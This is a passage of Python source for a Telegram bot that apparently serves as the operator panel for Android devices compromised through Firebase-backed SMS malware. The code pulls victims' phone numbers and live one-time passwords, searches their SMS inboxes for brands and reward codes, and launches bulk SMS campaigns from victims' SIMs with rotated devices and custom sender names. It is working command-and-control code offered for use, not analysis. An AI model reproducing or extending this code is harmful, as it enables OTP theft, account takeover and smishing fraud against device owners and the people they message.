        "📢 <b>BULK SMS — FIREBASE DB</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 <b>Online Firebase Devices:</b> <code>{len(online_devs)}</code>\n"
        f"🗃 <b>Preloaded DB Numbers:</b> <code>{preloaded_cnt}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 <b>Step 1 — Mode select karein:</b>\n"
        "• <b>📱 Single</b> — 1 target number par bhejein\n"
        "• <b>📢 Bulk</b> — Multiple numbers paste ya `.txt/.csv/.xlsx` upload karein\n"
        "• <b>🗃 Preloaded (Firebase DB)</b> — Already loaded Firebase DB numbers use karein"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("📱 Single", "bulk_src:single", "primary"), ib("📢 Bulk", "bulk_src:bulk", "success"))
    kb.add(ib(f"🗃 Preloaded ({preloaded_cnt} DB)", "bulk_src:preloaded", "success"))
    kb.add(ib(f"📜 History ({len(BULK_CAMPAIGNS)})", "bulk_campaigns", "primary"), ib("❌ Cancel", "main_menu", "danger"))
    safe_edit_or_send(chat_id, edit_msg_id, txt, reply_markup=kb)


def _prompt_bulk_sender_name_step(chat_id: int, user_id: int, summary_line: str, edit_msg_id: Optional[int] = None):
    st = get_state(user_id)
    st["step"] = "bulk_sender_name"
    set_state(user_id, **st)
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("⏭ Skip (Default)", "bulk_skip_sender", "primary"), ib("❌ Cancel", "main_menu", "danger"))
    safe_edit_or_send(
        chat_id,
        edit_msg_id,
        f"{summary_line}\n\n"
        "🏷 <b>Step 2 — Sender Name likhein:</b>\n"
        "Example: <code>PROMO</code>, <code>OFFER</code>, <code>ALERT</code>\n"
        "<i>(Ya Skip dabakar default device sender use karein)</i>",
        reply_markup=kb,
    )


def _prompt_bulk_message_step(chat_id: int, user_id: int, edit_msg_id: Optional[int] = None):
    st = get_state(user_id)
    st["step"] = "bulk_msg"
    set_state(user_id, **st)
    sname = st.get("sender_name") or "Default"
    total_loaded = len(st.get("all_targets", []))
    kb = types.InlineKeyboardMarkup()
    kb.add(ib("❌ Cancel", "main_menu", "danger"))
    safe_edit_or_send(
        chat_id,
        edit_msg_id,
        f"🏷 <b>Sender Name:</b> <code>{html.escape(sname)}</code> | 👥 <b>Loaded:</b> <code>{total_loaded}</code>\n\n"
        "💬 <b>Step 3 — SMS Message likh kar bhejein:</b>\n"
        "<i>Optional tags: <code>{{name}}</code>, <code>{{phone}}</code></i>",
        reply_markup=kb,
    )


def _prompt_bulk_count_step(chat_id: int, user_id: int, edit_msg_id: Optional[int] = None):
    st = get_state(user_id)
    st["step"] = "bulk_count"
    set_state(user_id, **st)
    total = len(st.get("all_targets", []))
    kb = types.InlineKeyboardMarkup(row_width=3)
    btns = []
    for n in (50, 100, 250, 500):
        if n < total:
            btns.append(ib(str(n), f"bulk_cnt:{n}", "primary"))
    if btns:
        kb.add(*btns)
    kb.add(ib(f"✅ ALL ({total})", "bulk_cnt:all", "success"))
    kb.add(ib("❌ Cancel", "main_menu", "danger"))
    safe_edit_or_send(
        chat_id,
        edit_msg_id,
        f"🎯 <b>Step 4 — Kitne numbers par bhejna hai?</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🗃 <b>Total Valid Loaded:</b> <b>{total}</b>\n"
        f"🏷 <b>Sender Name:</b> <code>{html.escape(st.get('sender_name') or 'Default')}</code>\n\n"
        f"Neeche se select karein (e.g. <b>100</b> ya <b>ALL</b>) ya custom number type karein:",
        reply_markup=kb,
    )


def send_bulk_preview_card(chat_id: int, user_id: int, edit_msg_id: Optional[int] = None):
    st = get_state(user_id)
    tid = st.get("bulk_tid", "")
    target = TARGET_REGISTRY.get(tid)
    targets = st.get("targets", [])
    msg_tpl = st.get("msg_tpl", "")
    sim_slot = int(st.get("sim_slot", 0))
    delay_sec = float(st.get("delay_sec", 1.0))
    sender_mode = st.get("sender_mode", "rotate")
    sender_name = st.get("sender_name", "")
    source_mode = st.get("source_mode", "bulk")
    if not target or not targets or not msg_tpl:
        safe_send_message(chat_id, "⚠️ Bulk session expired. Please start again.")
        return

    online_devs = get_online_sender_devices()
    sample_name = targets[0].get("name") or "Customer"
    preview_txt = msg_tpl.replace("{{name}}", sample_name).replace("{{phone}}", targets[0]["phone"]).strip()
    enc, chars, segs = estimate_sms_segments(preview_txt)

    src_label = {"single": "📱 Single", "bulk": "📢 Bulk List", "preloaded": "🗃 Preloaded Firebase DB"}.get(source_mode, "📢 Bulk")
    mode_lbl = f"🔀 Rotated ({len(online_devs)} different online devices)" if sender_mode == "rotate" else f"📱 Fixed ({target['phone']})"
    txt = (
        "📢 <b>READY TO SEND — CONFIRM MODE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📂 <b>Source:</b> <code>{src_label}</code>\n"
        f"🏷 <b>Sender Name:</b> <code>{html.escape(sender_name or 'Default')}</code>\n"
        f"🎯 <b>Target Count:</b> <b>{len(targets)}</b> / <code>{len(st.get('all_targets', targets))}</code>\n"
        f"📡 <b>Device Mode:</b> <code>{html.escape(mode_lbl)}</code>\n"
        f"📶 <b>Slot:</b> <b>SIM {sim_slot+1}</b> | ⏱ <b>Delay:</b> <code>{delay_sec}s</code> | 📏 <code>{chars} chars ({segs} seg)</code>\n\n"
        f"💬 <b>Message:</b>\n<blockquote>{html.escape(preview_txt[:320])}</blockquote>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "👇 <b>Choose Rotated (diff devices) or Fixed, then Send:</b>"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("🔀 Rotated (Diff Devices)", "bulk_setmode:rotate", "success" if sender_mode == "rotate" else "primary"),
        ib("📱 Fixed (1 Device)", "bulk_setmode:single", "success" if sender_mode == "single" else "primary"),
    )
    kb.add(
        ib("🟢 SIM 1" if sim_slot == 0 else "⚪ SIM 1", "bulk_prev_sim:0", "success" if sim_slot == 0 else "primary"),
        ib("🟢 SIM 2" if sim_slot == 1 else "⚪ SIM 2", "bulk_prev_sim:1", "success" if sim_slot == 1 else "primary"),
    )
    kb.add(
        ib("⚡ 0.5s", "bulk_delay:0.5", "success" if delay_sec == 0.5 else "primary"),
        ib("⏱ 1s", "bulk_delay:1.0", "success" if delay_sec == 1.0 else "primary"),
    )
    kb.add(
        ib(f"🚀 SEND NOW ({len(targets)} SMS)", "bulk_launch", "success"),
        ib("❌ Cancel", "main_menu", "danger"),
    )
    safe_edit_or_send(chat_id, edit_msg_id, txt, reply_markup=kb)


def run_bulk_sms_worker(
    chat_id: int,
    target: Dict[str, Any],
    targets: List[Dict[str, str]],
    msg_tpl: str,
    sim_slot: int,
    delay_sec: float,
    sender_mode: str = "rotate",
    append_opt_out: bool = False,
    sender_name: str = "",
):
    global BULK_LAST_REPORT
    BULK_SMS_STATE.update({"running": True, "stop_flag": False, "sent": 0, "failed": 0, "total": len(targets)})
    prog_msg = safe_send_message(
        chat_id,
        f"📢 <b>SENDING SMS STARTED...</b>\n<code>[▱▱▱▱▱▱▱▱▱▱] 0%</code> (0/{len(targets)})",
        parse_mode="HTML",
        reply_markup=types.InlineKeyboardMarkup().add(ib("⏹ Stop Sending", "bulk_stop", "danger"))
    )
    mid = prog_msg.message_id if prog_msg else None
    t0 = time.time()

    rotate_pool = get_online_sender_devices()
    if not rotate_pool:
        rotate_pool = [target]

    report_rows: List[Dict[str, Any]] = []
    last_from_phone = target.get("phone", "")

    try:
        for idx, rec in enumerate(targets, 1):
            if BULK_SMS_STATE.get("stop_flag"):
                add_to_queue(f"⏹ Bulk SMS stopped at {idx-1}/{len(targets)}")
                break
            to_ph = rec["phone"]
            sender_dev = rotate_pool[(idx - 1) % len(rotate_pool)] if sender_mode == "rotate" else target
            last_from_phone = sender_dev.get("phone", "")
            nm = rec.get("name") or "Customer"
            rendered = msg_tpl.replace("{{name}}", nm).replace("{{phone}}", to_ph).strip()
            _, _, segs = estimate_sms_segments(rendered)

            ok = False
            try:
                if ENGINE_INSTANCE and ENGINE_LOOP:
                    res = _run_async(
                        ENGINE_INSTANCE.send_sms_command(
                            sender_dev,
                            to_ph,
                            rendered,
                            sim_slot=sim_slot,
                            sender_name=sender_name,
                        ),
                        timeout=15,
                    )
                    ok = bool(res.get("ok"))
            except Exception:
                ok = False

            now_ist = datetime.now(IST).strftime("%I:%M:%S %p IST")
            st_str = "QUEUED" if ok else "FAILED"
            if ok:
                BULK_SMS_STATE["sent"] += 1
                persist_sent_sms_log(last_from_phone, f"+91{to_ph}", sim_slot, rendered, sender_dev.get("panel", ""), "✅ BULK_QUEUED", now_ist)
            else:
                BULK_SMS_STATE["failed"] += 1
                persist_sent_sms_log(last_from_phone, f"+91{to_ph}", sim_slot, rendered, sender_dev.get("panel", ""), "❌ BULK_FAIL", now_ist)

            report_rows.append({
                "phone": f"+91{to_ph}",
                "name": nm,
                "from_device": last_from_phone,
                "status": st_str,
                "segments": segs,
                "ts_ist": now_ist,
                "raw_target": rec,
            })

            if idx == 1 or idx % 3 == 0 or idx == len(targets):
                pct = int((idx / max(1, len(targets))) * 100)
                bar = "▰" * (pct // 10) + "▱" * (10 - (pct // 10))
                safe_edit_or_send(
                    chat_id, mid,
                    f"📢 <b>SENDING SMS ({idx}/{len(targets)})</b>\n"
                    f"<code>[{bar}] {pct}%</code>\n"
                    f"📡 <b>From:</b> <code>{html.escape(str(last_from_phone))}</code> → 🎯 <code>{to_ph}</code>\n"
                    f"✅ <b>Sent/Queued:</b> <code>{BULK_SMS_STATE['sent']}</code> | ❌ <b>Failed:</b> <code>{BULK_SMS_STATE['failed']}</code>",
                    reply_markup=types.InlineKeyboardMarkup().add(ib("⏹ Stop Sending", "bulk_stop", "danger"))
                )
            if idx < len(targets) and not BULK_SMS_STATE.get("stop_flag"):
                time.sleep(max(0.3, delay_sec))
    finally:
        BULK_SMS_STATE["running"] = False

    elapsed = round(time.time() - t0, 1)
    with DATA_LOCK:
        BULK_LAST_REPORT = report_rows
        BULK_SMS_STATE["last_meta"] = {
            "target": target,
            "msg_tpl": msg_tpl,
            "sim_slot": sim_slot,
            "delay_sec": delay_sec,
            "sender_mode": sender_mode,
            "sender_name": sender_name,
        }

    persist_bulk_campaign_summary({
        "sender_mode": f"{sender_mode}{' (' + sender_name + ')' if sender_name else ''}",
        "total_targets": len(targets),
        "sent_count": BULK_SMS_STATE["sent"],
        "failed_count": BULK_SMS_STATE["failed"],
        "skipped_optout": 0,
        "duration_sec": elapsed,
        "preview": msg_tpl[:120],
        "ts_ist": datetime.now(IST).strftime("%d-%b %I:%M %p IST"),
    })

    stopped_note = " (Stopped Early)" if BULK_SMS_STATE.get("stop_flag") else ""
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("📥 CSV Report", "bulk_export_csv", "success"), ib("📢 New Bulk SMS", "bulksms_start", "primary"))
    if BULK_SMS_STATE["failed"] > 0:
        kb.add(ib(f"🔄 Retry Failed ({BULK_SMS_STATE['failed']})", "bulk_retry_failed", "danger"), ib("🏠 Dashboard", "main_menu", "primary"))
    else:
        kb.add(ib("🏠 Dashboard", "main_menu", "primary"))

    safe_edit_or_send(
        chat_id, mid,
        f"🏁 <b>BULK SMS COMPLETE{stopped_note}!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Mode:</b> <code>{'Rotated (' + str(len(rotate_pool)) + ' devices)' if sender_mode == 'rotate' else target['phone']}</code> (SIM {sim_slot+1})\n"
        f"🏷 <b>Sender Name:</b> <code>{html.escape(sender_name or 'Default')}</code>\n"
        f"✅ <b>Sent/Queued:</b> <b>{BULK_SMS_STATE['sent']}</b> / <code>{len(targets)}</code>\n"
        f"❌ <b>Failed:</b> <code>{BULK_SMS_STATE['failed']}</code> | ⏱ <code>{elapsed}s</code>",
        reply_markup=kb
    )


def send_bulk_campaigns_history(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        camps = list(BULK_CAMPAIGNS[:12])
    lines = [
        f"📜 <b>BULK SMS HISTORY ({len(BULK_CAMPAIGNS)})</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    if not camps:
        lines.append("<i>Abhi tak koi Bulk SMS campaign run nahi hua.</i>")
    else:
        for i, c in enumerate(camps, 1):
            lines.append(
                f"<b>{i}.</b> [{html.escape(c['sender_mode'])}] {c['sent_count']}/{c['total_targets']} OK (❌ {c['failed_count']}) | {c['duration_sec']}s\n"
                f"   🕒 <i>{html.escape(c['ts_ist'])}</i> — {html.escape(c['preview'][:50])}"
            )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("📢 New Bulk SMS", "bulksms_start", "success"), ib("📥 Last CSV Report", "bulk_export_csv", "primary"))
    kb.add(ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def dispense_batch_numbers(chat_id: int, count: int = 5):
    if not STORE.get("panels"):
        safe_send_message(chat_id, "❌ Pehle Firebase panels load karein.", parse_mode="HTML")
        return

    batch: List[Dict[str, Any]] = []
    for _ in range(count):
        c = _pop_next_fresh_candidate()
        if not c:
            break
        batch.append(c)

    if not batch and ENGINE_INSTANCE and ENGINE_LOOP:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
        for _ in range(count):
            c = _pop_next_fresh_candidate()
            if not c:
                break
            batch.append(c)

    if not batch:
        safe_send_message(chat_id, "⚠️ <b>No live online numbers left for batch.</b>", parse_mode="HTML")
        return

    tids: List[str] = []
    lines = [
        f"📦 <b>BATCH {len(batch)} FRESH ONLINE NUMBERS</b> ⚡",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    for idx, c in enumerate(batch, 1):
        ph = c["phone"]
        v = c.get("vitality", {})
        rel, exact = format_msg_time(c.get("last_msg_ts", 0.0))
        STATS["dispensed"] += 1
        persist_used_number(ph)
        ce = {
            "phone": ph,
            "cid": c["cid"],
            "panel": c["panel"],
            "panel_entry": c.get("panel_entry", c["panel"]),
            "sms_subpath": c.get("sms_subpath", "messages"),
            "claimed_at": time.time(),
            "vitality": v,
        }
        persist_claimed_entry(ce)
        tid = register_target(ce)
        tids.append(tid)
        lines.append(
            f"<b>{idx}.</b> <code>{ph}</code> | {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"   🕒 <code>{exact} ({rel})</code>"
        )

    rebuild_filtered_pools_from_cache()
    lines.append(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n🟢 <b>Remaining Live:</b> <code>{STATS['total_live_numbers']}</code>")

    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"🔥 Stream All {len(batch)} OTPs", f"streambatch:{','.join(tids)}", "success"),
        ib("📦 Extract Another 5", "extract_batch_5", "primary")
    )
    safe_send_message(chat_id, "\n".join(lines), parse_mode="HTML", reply_markup=kb)


# ─── ADMIN GATE & HANDLERS ───────────────────────────────────────────────────
def check_admin_access(message_or_call) -> bool:
    uid = message_or_call.from_user.id
    if uid != ADMIN_USER_ID:
        chat_id = message_or_call.chat.id if hasattr(message_or_call, "chat") else message_or_call.message.chat.id
        if hasattr(message_or_call, "id") and hasattr(message_or_call, "data"):
            try:
                bot.answer_callback_query(message_or_call.id, "⛔ Admin only.", show_alert=True)
            except Exception:
                pass
        safe_send_message(chat_id, f"⛔ <b>Access Denied!</b> Admin (<code>{ADMIN_USER_ID}</code>) only.", parse_mode="HTML")
        return False
    return True


@bot.message_handler(commands=["start", "menu", "help"])
def start_command(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    STORE["last_chat_id"] = chat_id
    save_store()
    pop_state(message.from_user.id)
    send_dashboard(chat_id, attach_reply_kb=True)


@bot.message_handler(commands=["extract", "batch", "rank", "search", "services", "rescan", "stop", "bigbon", "claimed", "vault", "filters", "panels", "bulksms"])
def quick_commands(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    parts = (message.text or "").split(None, 1)
    cmd = parts[0].lower()
    arg = parts[1].strip() if len(parts) > 1 else ""

    if cmd == "/extract":
        dispense_fresh_number(chat_id)
    elif cmd == "/bulksms":
        start_bulk_sms_wizard(chat_id, message.from_user.id)
    elif cmd == "/batch":
        dispense_batch_numbers(chat_id, 5)
    elif cmd == "/rank":
        send_rank_browser(chat_id, 0)
    elif cmd == "/services":
        send_service_radar(chat_id)
    elif cmd == "/search":
        if arg:
            _render_search_results(chat_id, arg)
        else:
            set_state(message.from_user.id, step="global_search")
            safe_send_message(chat_id, "🔍 <b>Send keyword, sender, or phone to search across all online devices:</b>", parse_mode="HTML")
    elif cmd == "/claimed":
        send_claimed_and_vault_menu(chat_id, tab="claimed")
    elif cmd == "/vault":
        send_claimed_and_vault_menu(chat_id, tab="vault")
    elif cmd == "/filters":
        send_filter_menu_message(chat_id)
    elif cmd == "/panels":
        send_panels_list_message(chat_id)
    elif cmd == "/bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        send_filter_menu_message(chat_id)
    elif cmd == "/rescan":
        _trigger_interactive_rescan(chat_id)
    elif cmd == "/stop":
        _stop_all_streams_clean(chat_id)


def _stop_all_streams_clean(chat_id: int):
    stopped = 0
    for sinfo in list(ACTIVE_STREAMS.values()):
        t = sinfo.get("task")
        if t and not t.done() and ENGINE_LOOP:
            ENGINE_LOOP.call_soon_threadsafe(t.cancel)
            stopped += 1
    ACTIVE_STREAMS.clear()
    safe_send_message(chat_id, f"⏹ <b>Stopped {stopped} active stream(s).</b>", parse_mode="HTML", reply_markup=get_reply_keyboard())


def _trigger_interactive_rescan(chat_id: int):
    if IS_SCANNING:
        safe_send_message(chat_id, "⏳ <b>Online scan already chal raha hai — Live Radar dekhein!</b>", parse_mode="HTML")
        return
    msg = safe_send_message(chat_id, "🔄 <b>Starting Online-Only Sweep...</b>\n<code>[▱▱▱▱▱▱▱▱▱▱] 0%</code>", parse_mode="HTML")
    mid = msg.message_id if msg else None

    def _runner():
        if not ENGINE_INSTANCE or not ENGINE_LOOP:
            return
        fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.scan_and_rank_all_devices(), ENGINE_LOOP)
        last_txt = ""
        while not fut.done():
            time.sleep(2.5)
            if fut.done():
                break
            done = SCAN_PROGRESS.get("done", 0)
            tot = max(1, SCAN_PROGRESS.get("total", 1))
            pct = min(99, int((done / tot) * 100))
            bar = "▰" * (pct // 10) + "▱" * (10 - (pct // 10))
            txt = (
                f"🔄 <b>{html.escape(SCAN_PROGRESS.get('phase', 'Scanning'))}</b>\n"
                f"<code>[{bar}] {pct}%</code> ({done}/{tot})\n"
                f"📡 <b>Online Found:</b> <code>{STATS['total_online_raw']}</code>"
            )
            if txt != last_txt and mid:
                last_txt = txt
                safe_edit_or_send(chat_id, mid, txt)
        try:
            fut.result()
            final_txt = (
                f"✅ <b>Online Scan Complete!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🟢 <b>TOTAL LIVE NUMBERS:</b> <b>{STATS['total_live_numbers']}</b>\n"
                f"📡 <b>Raw Online:</b> <code>{STATS['total_online_raw']}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
                f"📂 <b>Panels:</b> <code>{STATS['alive_panels']}</code> Alive | 🔒 <code>{STATS['locked_panels']}</code> Locked (423)\n"
                f"⏱ <b>Sweep Time:</b> <code>{LAST_SCAN_DURATION}s</code>"
            )
            safe_edit_or_send(chat_id, mid, final_txt, reply_markup=get_main_menu_keyboard())
        except Exception as ex:
            safe_edit_or_send(chat_id, mid, f"❌ Scan error: <code>{html.escape(str(ex))}</code>")

    threading.Thread(target=_runner, daemon=True).start()


def _render_search_results(chat_id: int, query_str: str):
    hits = search_global_online_cache(query_str, limit=10)
    if not hits:
        safe_send_message(
            chat_id,
            f"🔍 <b>Global Search:</b> <code>{html.escape(query_str)}</code>\n❌ Koi matching SMS/number online pool mein nahi mila.",
            parse_mode="HTML"
        )
        return
    lines = [
        f"🔍 <b>SEARCH HITS FOR:</b> <code>{html.escape(query_str)}</code> ({len(hits)})",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, (dev, sender, snippet, ts_ms) in enumerate(hits, 1):
        ph = dev["phone"]
        rel, _ = format_msg_time(ts_ms)
        lines.append(
            f"<b>{i}.</b> <code>{ph}</code> — <b>[{html.escape(sender[:16])}]</b> <i>({rel})</i>\n"
            f"   💬 {html.escape(snippet)}"
        )
        tid = register_target(dev)
        kb.add(ib(f"⚡ Stream {ph}", f"stream:{tid}", "success"), ib(f"📩 Inbox {ph[-4:]}", f"fetch:{tid}", "primary"))
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    safe_send_message(chat_id, "\n".join(lines), parse_mode="HTML", reply_markup=kb)


@bot.message_handler(content_types=["document"])
def handle_document_upload(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    user_id = message.from_user.id
    doc = message.document
    file_name = doc.file_name or "panels.txt"
    try:
        file_info = bot.get_file(doc.file_id)
        raw_bytes = bot.download_file(file_info.file_path)

        st = get_state(user_id)
        if st.get("step") == "bulk_targets":
            targets, dupes, invalid, _ = extract_bulk_targets_from_bytes(file_name, raw_bytes)
            if not targets:
                safe_send_message(chat_id, f"❌ No valid 10-digit target numbers found in <code>{html.escape(file_name)}</code>.", parse_mode="HTML")
                return
            st["all_targets"] = targets
            st["targets"] = targets
            st["source_mode"] = "bulk"
            set_state(user_id, **st)
            _prompt_bulk_sender_name_step(
                chat_id,
                user_id,
                f"📢 <b>BULK FILE LOADED ({html.escape(file_name)})</b>\n"
                f"✅ Valid Unique: <b>{len(targets)}</b> | ⚠️ Dupes: <code>{dupes}</code> | ❌ Invalid: <code>{invalid}</code>",
            )
            return

        try:
            content = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            content = raw_bytes.decode("latin-1", errors="ignore")

        added, dupes, total = _add_panels_from_text(content)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())

        if total == 0:
            safe_send_message(chat_id, f"❌ No valid Firebase URLs found in <code>{html.escape(file_name)}</code>.", parse_mode="HTML")
        else:
            safe_send_message(
                chat_id,
                f"🎉 <b>Panels Loaded ({html.escape(file_name)}):</b> Found <code>{total}</code> | Added <code>{added}</code> | Dupes <code>{dupes}</code> | Total <code>{len(STORE['panels'])}</code>\n⚡ <i>Background online scan started.</i>",
                parse_mode="HTML",
                reply_markup=get_reply_keyboard()
            )
    except Exception as e:
        safe_send_message(chat_id, f"❌ File read error: <code>{html.escape(str(e))}</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: True)
def handle_text(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    user_id = message.from_user.id
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    raw_text = (message.text or "").strip()
    low = raw_text.lower()

    if low in ("🏠 main menu", "main menu", "menu", "back", "wapas", "cancel", "home", "🏠 dashboard"):
        pop_state(user_id)
        send_dashboard(chat_id, attach_reply_kb=True)
        return

    if raw_text.startswith("⚡ Extract Fresh Number") or raw_text.startswith("⚡ Extract Number"):
        pop_state(user_id)
        dispense_fresh_number(chat_id)
        return

    if raw_text == "📦 Extract 5 Batch":
        pop_state(user_id)
        dispense_batch_numbers(chat_id, 5)
        return

    if raw_text in ("📊 Live Rank Browser", "📊 Live Rank Top 10"):
        pop_state(user_id)
        send_rank_browser(chat_id, 0)
        return

    if raw_text == "🔍 Global SMS Search":
        set_state(user_id, step="global_search")
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("❌ Cancel", "main_menu", "danger"))
        safe_send_message(
            chat_id,
            "🔍 <b>GLOBAL ONLINE SMS SEARCH</b>\n\n"
            "Koi bhi <b>Sender, Brand, Keyword, ya Phone</b> likh kar bhejein (e.g. <code>BGCITY</code>, <code>Swiggy</code>, <code>Reward Code</code>):",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if raw_text in ("📋 My Claimed & OTPs", "📋 My Claimed Numbers"):
        pop_state(user_id)
        send_claimed_and_vault_menu(chat_id, tab="claimed")
        return

    if raw_text == "🎯 Filter Rules":
        pop_state(user_id)
        send_filter_menu_message(chat_id)
        return

    if raw_text == "🏷 Service Radar":
        pop_state(user_id)
        send_service_radar(chat_id)
        return

    if raw_text == "📡 Live Radar":
        pop_state(user_id)
        send_live_radar_message(chat_id)
        return

    if raw_text == "🔄 Re-Scan Online":
        pop_state(user_id)
        _trigger_interactive_rescan(chat_id)
        return

    if raw_text in ("📂 Panels & Settings", "⚙️ Settings", "📂 Panels"):
        pop_state(user_id)
        send_panels_and_settings_hub(chat_id)
        return

    if raw_text == "⏹ Stop Streams":
        pop_state(user_id)
        _stop_all_streams_clean(chat_id)
        return

    if raw_text == "📢 Bulk SMS":
        pop_state(user_id)
        start_bulk_sms_wizard(chat_id, user_id)
        return

    # State machine
    st = get_state(user_id)
    step = st.get("step")

    if step == "bulk_single_target":
        ph = clean_phone(raw_text)
        if not ph:
            safe_send_message(chat_id, "⚠️ Valid 10-digit target number bhejein (e.g. <code>9876543210</code>).", parse_mode="HTML")
            return
        targets = [{"phone": ph, "name": ""}]
        st["source_mode"] = "single"
        st["all_targets"] = targets
        st["targets"] = targets
        set_state(user_id, **st)
        _prompt_bulk_sender_name_step(
            chat_id,
            user_id,
            f"📱 <b>Single Target Set:</b> <code>+91{ph}</code>",
        )
        return

    if step == "bulk_targets":
        targets, dupes, invalid, _ = extract_bulk_targets(raw_text)
        if not targets:
            safe_send_message(chat_id, "⚠️ Koi valid 10-digit target number nahi mila. Dobara bhejein ya `.txt`/`.csv`/`.xlsx` upload karein.", parse_mode="HTML")
            return
        st["source_mode"] = "bulk"
        st["all_targets"] = targets
        st["targets"] = targets
        set_state(user_id, **st)
        _prompt_bulk_sender_name_step(
            chat_id,
            user_id,
            f"✅ <b>Targets Loaded:</b> <b>{len(targets)}</b> (Dupes: {dupes} | Invalid: {invalid})",
        )
        return

    if step == "bulk_sender_name":
        st["sender_name"] = "" if low in ("skip", "default", "-") else raw_text.strip()[:32]
        set_state(user_id, **st)
        _prompt_bulk_message_step(chat_id, user_id)
        return

    if step == "bulk_msg":
        st["msg_tpl"] = raw_text.strip()
        if not st["msg_tpl"]:
            safe_send_message(chat_id, "⚠️ Empty message allowed nahi hai. SMS text likhein.")
            return
        all_t = st.get("all_targets", [])
        if st.get("source_mode") == "single" or len(all_t) <= 1:
            st["targets"] = all_t[:1]
            st["step"] = "bulk_preview"
            set_state(user_id, **st)
            send_bulk_preview_card(chat_id, user_id)
        else:
            set_state(user_id, **st)
            _prompt_bulk_count_step(chat_id, user_id)
        return

    if step == "bulk_count":
        all_t = st.get("all_targets", [])
        if low in ("all", "full", "max"):
            limit = len(all_t)
        else:
            m_num = re.search(r"\d+", raw_text)
            limit = int(m_num.group(0)) if m_num else 0
        if limit <= 0:
            safe_send_message(chat_id, "⚠️ Valid target count likhein (e.g. <code>100</code> ya <code>ALL</code>).", parse_mode="HTML")
            return
        st["targets"] = all_t[:min(limit, len(all_t))]
        st["step"] = "bulk_preview"
        set_state(user_id, **st)
        send_bulk_preview_card(chat_id, user_id)
        return

    if step == "global_search":
        pop_state(user_id)
        _render_search_results(chat_id, raw_text)
        return

    if step == "filter_sender":
        if "|" in raw_text:
            s_part, m_part = raw_text.split("|", 1)
            sender_val = "*" if s_part.strip().lower() in ("", "*", "any", "all") else s_part.strip()
            msg_val = "*" if m_part.strip().lower() in ("", "*", "any", "all") else m_part.strip()
            set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
            _ask_filter_mode(chat_id, sender_val, msg_val)
            return

        sender_val = "*" if low in ("*", "any", "all") else raw_text
        set_state(user_id, step="filter_msg", sender=sender_val)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            f"✅ <b>Sender:</b> <code>{html.escape(sender_val)}</code>\n\n"
            "💬 <b>Step 2/3 — Message Keyword / Pattern likhein:</b>\n"
            "<i>Example: <code>OTP</code> ya <code>Reward Code, verify</code> ya <code>re:\\b\\d{7}\\b</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if step == "filter_msg":
        msg_val = "*" if low in ("*", "any", "all") else raw_text
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
        _ask_filter_mode(chat_id, sender_val, msg_val)
        return

    if "firebaseio.com" in low or "firebasedatabase.app" in low or "?s=" in low:
        added, dupes, total = _add_panels_from_text(raw_text)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())
        safe_send_message(
            chat_id,
            f"✅ <b>Panels Added:</b> <code>{added}</code> (Dupes: {dupes} | Total: <code>{len(STORE['panels'])}</code>)",
            parse_mode="HTML",
            reply_markup=get_reply_keyboard()
        )
        return

    ph = clean_phone(raw_text)
    if ph and len(re.sub(r"\D", "", raw_text)) <= 13:
        target = None
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
